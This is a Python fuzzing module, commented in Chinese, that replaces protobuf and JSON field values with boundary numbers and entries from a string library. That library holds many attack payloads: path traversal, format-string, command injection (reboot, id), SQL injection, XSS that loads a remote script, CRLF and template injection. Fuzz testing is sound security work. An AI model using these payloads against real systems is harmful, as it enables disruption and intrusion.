# -*- coding: utf-8 -*-
import sys
import random
# 导入protobuf描述符：用于解析protobuf字段类型/标签等元信息
from google.protobuf.descriptor import FieldDescriptor

# ====================== Protobuf字段类型常量映射（参考官方定义） ======================
#   TYPE_DOUBLE         = 1    # 双精度浮点
#   TYPE_FLOAT          = 2    # 单精度浮点
#   TYPE_INT64          = 3    # 64位有符号整数
#   TYPE_UINT64         = 4    # 64位无符号整数
#   TYPE_INT32          = 5    # 32位有符号整数
#   TYPE_FIXED64        = 6    # 64位固定长度整数
#   TYPE_FIXED32        = 7    # 32位固定长度整数
#   TYPE_BOOL           = 8    # 布尔值
#   TYPE_STRING         = 9    # 字符串
#   TYPE_GROUP          = 10   # 已废弃
#   TYPE_MESSAGE        = 11   # 嵌套消息
#   TYPE_BYTES          = 12   # 字节数组
#   TYPE_UINT32         = 13   # 32位无符号整数
#   TYPE_ENUM           = 14   # 枚举
#   TYPE_SFIXED32       = 15   # 32位有符号固定长度整数
#   TYPE_SFIXED64       = 16   # 64位有符号固定长度整数
#   TYPE_SINT32         = 17   # 32位有符号变长整数
#   TYPE_SINT64         = 18   # 64位有符号变长整数
#   MAX_TYPE            = 18

# ====================== 数值类型边界值定义（用于模糊测试的极值覆盖） ======================
max_int32 = 2 ** 31 - 1  # 32位有符号整数最大值：2147483647
min_int32 = -2 ** 31  # 32位有符号整数最小值：-2147483648
max_int64 = 2 ** 63 - 1  # 64位有符号整数最大值：9223372036854775807
min_int64 = -2 ** 63  # 64位有符号整数最小值：-9223372036854775808
max_uint32 = 2 ** 32 - 1  # 32位无符号整数最大值：4294967295
max_uint64 = 2 ** 64 - 1  # 64位无符号整数最大值：18446744073709551615
max_float32 = (1 - 2 ** -23) * 2 ** 127  # 32位浮点最大值
min_float32 = 2 ** -126  # 32位浮点最小值
max_float64 = sys.float_info.max  # 64位浮点最大值（系统定义）
min_float64 = sys.float_info.min  # 64位浮点最小值（系统定义）

# ====================== 模糊测试字符串库（覆盖常见漏洞触发场景） ======================
# 包含：超长字符串、路径遍历、格式化字符串、命令注入、特殊字符、多语言字符、SQL/JS注入等
Fuzz_String_library = [
    "",  # 空字符串
    # 超长路径类字符串
    "/.:/" + "A" * 5000 + "\x00\x00",
    "/.../" + "B" * 5000 + "\x00\x00",
    "/.../.../.../.../.../.../.../.../.../.../",
    # 路径遍历攻击
    "/../../../../../../../../../../../../etc/passwd",
    "/../../../../../../../../../../../../boot.ini",
    "..:..:..:..:..:..:..:..:..:..:..:..:..:",
    # Windows路径遍历
    "\\\\*",
    "\\\\?\\",
    # 重复特殊字符
    "/\\" * 5000,
    "/." * 5000,
    # 特殊符号组合
    "!@#$%%^#$%#$@#$%$$@#$%^^**(()",
    # 十六进制编码字符
    "%01%02%03%04%0a%0d%0aADSF",
    "%01%02%03@%04%0a%0d%0aADSF",
    "\x01\x02\x03\x04",
    # 空字节注入
    "/%00/",
    "%00/",
    "%00",
    "%u0000",
    "%\xfe\xf0%\x00\xff",
    "%\xfe\xf0%\x01\xff" * 20,
    # 格式化字符串漏洞触发
    "%n" * 100,
    "%n" * 500,
    '"%n"' * 500,
    "%s" * 100,
    '"%s"' * 500,
    # 命令注入（Linux/Windows）
    "|touch /tmp/SULLEY",
    ";touch /tmp/SULLEY;",
    "|notepad",
    ";notepad;",
    "\nnotepad\n",
    "|reboot",
    ";reboot;",
    "\nreboot\n",
    # fuzzdb命令注入Payload（覆盖多种注入语法）
    "a)|reboot;",
    "CMD=$'reboot';$CMD",
    "a;reboot",
    "a)|reboot",
    "|reboot;",
    "'reboot'",
    '^CMD=$"reboot";$CMD',
    "`reboot`",
    "%0DCMD=$'reboot';$CMD",
    "/index.html|reboot|",
    "%0a reboot %0a",
    "|reboot|",
    "||reboot;",
    ";reboot/n",
    "id",
    ";id",
    "a;reboot|",
    "&reboot&",
    "%0Areboot",
    "a);reboot",
    "$;reboot",
    '&CMD=$"reboot";$CMD',
    '&&CMD=$"reboot";$CMD',
    ";reboot",
    "id;",
    ";reboot;",
    "&CMD=$'reboot';$CMD",
    "& reboot &",
    "; reboot",
    "&&CMD=$'reboot';$CMD",
    "reboot",
    "^CMD=$'reboot';$CMD",
    ";CMD=$'reboot';$CMD",
    "|reboot",
    "<reboot;",
    "FAIL||reboot",
    "a);reboot|",
    '%0DCMD=$"reboot";$CMD',
    "reboot|",
    "%0Areboot%0A",
    "a;reboot;",
    'CMD=$"reboot";$CMD',
    "&&reboot",
    "||reboot|",
    "&&reboot&&",
    "^reboot",
    ";|reboot|",
    "|CMD=$'reboot';$CMD",
    "|nid",
    "&reboot",
    "a|reboot",
    "<reboot%0A",
    'FAIL||CMD=$"reboot";$CMD',
    "$(reboot)",
    "<reboot%0D",
    ";reboot|",
    "id|",
    "%0Dreboot",
    "%0Areboot%0A",
    "%0Dreboot%0D",
    ";system('reboot')",
    '|CMD=$"reboot";$CMD',
    ';CMD=$"reboot";$CMD',
    "<reboot",
    "a);reboot;",
    "& reboot",
    "| reboot",
    "FAIL||CMD=$'reboot';$CMD",
    '<!--#exec cmd="reboot"-->',
    "reboot;",
    # 二进制特征值（死牛肉）
    "\xde\xad\xbe\xef",
    "\xde\xad\xbe\xef" * 10,
    "\xde\xad\xbe\xef" * 100,
    "\xde\xad\xbe\xef" * 1000,
    "\xde\xad\xbe\xef" * 10000,
    # 换行符重复
    "\r\n" * 100,
    # 特殊符号重复
    "<>" * 500,
    # 多语言特殊字符（覆盖编码漏洞）
    "これはテスト文字です",  # 日语
    "테스트 문자입니다",  # 韩语
    "Voici le caractère test",  # 法语
    "Das ist ein testcharakter",  # 德语
    "Это тестовый символ",  # 俄语
    "Este es el carácter de prueba",  # 西班牙语
    "Este é o caráter de teste",  # 葡萄牙语
    "Questo è il carattere di prova",  # 意大利语
    "Đó là ký tự thử nghiệm",  # 越南语
    "Ini karakter tesnya",  # 印尼语
    "هذا هو رمز الاختبار",  # 阿拉伯语
    "Dit is het testkarakter",  # 荷兰语
    "นี่คือ ตัวละครทดสอบ",  # 泰语
    # 特殊符号（货币/符号）
    "¢£¤¥¦§",
    "ĀāĂăƍƎƏƐ",
    "ȏo̓o̿",
    "ͰͱͲͳͶͻϐϰ",
    "ЀЋЛЩє",
    "ԄԙԞԤԧ",
    "⁋⁙⁐⁅‽",
    "₠₤₪₳₫€",
    "℉ℋℎℒℝ℡Ω",
    "←→↟↬⇺⇲",
    "✂✌✔✕✪❤❻➽",
    # SQL注入Payload
    "SELECT 1,2,IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1))/*'XOR(IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1)))OR'|\"XOR(IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1)))OR\"*/ FROM some_table WHERE ex = %s",
    "/../../../../etc/%s",
    "SLEEP(1) /*' or SLEEP(1) or '\" or SLEEP(1) or \"*/%s",
    # XSS注入Payload
    "</script><svg/onload='+/\"/+/onmouseover=1/+(s=document.createElement(/script/.source),s.stack=Error().stack,s.src=(/,/+/%s.net/).slice(2),document.documentElement.appendChild(s))//'>",
    # 命令注入通用Payload
    "%s&sleep 5&id'\\\"\x600&sleep 5&id\x60'",
    "..\\..\\..\\..\\%s.ini",
    "data:text/html,https://%s:a.it@www.\\it",
    "file:///proc/self/%s",
    "\x0d\x0aCC: %s@mail.it\x0d\x0aLocation: www.google.it",
    "||cmd.exe&&id||%s",
    # 模板注入Payload
    "${7*7}a{{%s}}b",
    "{{'%s'*7}}",
    "#{%%x['%s']}+foo"
]


# ====================== Protobuf字段模糊值生成函数 ======================
# 功能：根据protobuf字段类型，生成随机模糊值（覆盖边界值/异常值）
# 参数：
#   field - protobuf字段描述符（包含类型/标签等信息）
#   value - 原始字段值
def generate_proto_random_value(field, value):
    # 32位有符号整数（INT32/SINT32）
    if field.type == FieldDescriptor.TYPE_INT32 or field.type == FieldDescriptor.TYPE_SINT32:
        numbers = [0, 1, -1, value, max_int32, min_int32, random.randint(min_int32, max_int32)]
        return random.choice(numbers)
    # 32位无符号整数（UINT32）
    elif field.type == FieldDescriptor.TYPE_UINT32:
        numbers = [0, 1, value, max_uint32, random.randint(0, max_uint32)]
        return random.choice(numbers)
    # 64位有符号整数（INT64/SINT64）
    elif field.type == FieldDescriptor.TYPE_INT64 or field.type == FieldDescriptor.TYPE_SINT64:
        numbers = [0, 1, -1, value, max_int64, min_int64, random.randint(min_int64, max_int64)]
        return random.choice(numbers)
    # 64位无符号整数（UINT64）
    elif field.type == FieldDescriptor.TYPE_UINT64:
        numbers = [0, 1, value, max_uint64, random.randint(0, max_uint64)]
        return random.choice(numbers)
    # 单精度浮点（FLOAT）
    elif field.type == FieldDescriptor.TYPE_FLOAT:
        numbers = [0, 0.1, -0.1, value, max_float32, min_float32, -min_float32, -max_float32,
                   random.uniform(-max_float32, max_float32), random.randint(-2147483647, 2147483647) * 0.1]
        return random.choice(numbers)
    # 双精度浮点（DOUBLE）
    elif field.type == FieldDescriptor.TYPE_DOUBLE:
        numbers = [0, 0.1, -0.1, value, max_float64, min_float64, -min_float64, -max_float64,
                   random.uniform(-max_float64, max_float64), random.randint(-2147483647, 2147483647) * 0.1]
        return random.choice(numbers)
    # 字符串（STRING）：从模糊字符串库随机选择
    elif field.type == FieldDescriptor.TYPE_STRING:
        return random.choice(Fuzz_String_library)
    # 字节数组（BYTES）：字符串库内容编码为UTF-8字节
    elif field.type == FieldDescriptor.TYPE_BYTES:
        return random.choice(Fuzz_String_library).encode('utf-8')
    # 其他类型（枚举/布尔/嵌套消息等）：返回原始值（由上层递归处理）
    else:
        return value


# ====================== Protobuf对象模糊测试核心函数 ======================
# 功能：递归遍历protobuf对象的所有字段，替换为模糊值
# 参数：
#   proto_obj - 待模糊的protobuf对象实例
def change_protobuf_fields(proto_obj):
    # 遍历protobuf对象的所有字段描述符
    for field in proto_obj.DESCRIPTOR.fields:
        # 跳过可选且未设置的字段
        if field.label == FieldDescriptor.LABEL_OPTIONAL and not proto_obj.HasField(field.name):
            continue
        # 获取字段当前值
        value = getattr(proto_obj, field.name)

        # 处理重复字段（LABEL_REPEATED：列表类型）
        if field.label == FieldDescriptor.LABEL_REPEATED:
            # 嵌套消息类型：递归处理每个子对象
            if field.type == FieldDescriptor.TYPE_MESSAGE:
                for item in value:
                    change_protobuf_fields(item)
            # 基础类型：为每个元素生成模糊值
            else:
                items = []
                for item in value:
                    items.append(generate_proto_random_value(field, item))
                # 替换原字段值
                setattr(proto_obj, field.name, items)
        # 处理非重复字段
        else:
            # 嵌套消息类型：递归处理子对象
            if field.type == FieldDescriptor.TYPE_MESSAGE:
                change_protobuf_fields(value)
            # 基础类型：生成模糊值并替换
            else:
                setattr(proto_obj, field.name, generate_proto_random_value(field, value))


# ====================== JSON对象模糊测试函数 ======================
# 功能：递归遍历JSON对象（dict/list），替换所有值为模糊值
# 参数：
#   json_obj - 待模糊的JSON对象（dict/list/基础类型）
def generate_fuzz_json(json_obj):
    # 字典类型：递归处理每个键值对
    if isinstance(json_obj, dict):
        return {k: generate_fuzz_json(v) for k, v in json_obj.items()}
    # 列表类型：递归处理每个元素
    elif isinstance(json_obj, list):
        return [generate_fuzz_json(item) for item in json_obj]
    # 字符串类型：从模糊字符串库随机选择
    elif isinstance(json_obj, str):
        return random.choice(Fuzz_String_library)
    # 整数/浮点类型：生成边界值/随机值
    elif isinstance(json_obj, int) or isinstance(json_obj, float):
        return (
            # 整数类型模糊值
            random.choice(
                [
                    0,
                    -1,
                    json_obj,
                    max_int64,
                    min_int64,
                    max_int32,
                    min_int32,
                    random.uniform(-1, 1),
                    random.randint(min_int64, max_int64)
                ]
            )
            if isinstance(json_obj, int)
            # 浮点类型模糊值
            else random.choice(
                [
                    0,
                    0.1,
                    -0.1,
                    json_obj,
                    max_float64,
                    min_float64,
                    -min_float64,
                    -max_float64,
                    random.uniform(-max_float64, max_float64),
                    random.randint(-2147483647, 2147483647) * 0.1
                ]
            )
        )
    # 布尔类型：随机取反
    elif isinstance(json_obj, bool):
        return random.choice([True, False])
    # 其他类型（None/日期等）：返回原始值
    else:
        return json_obj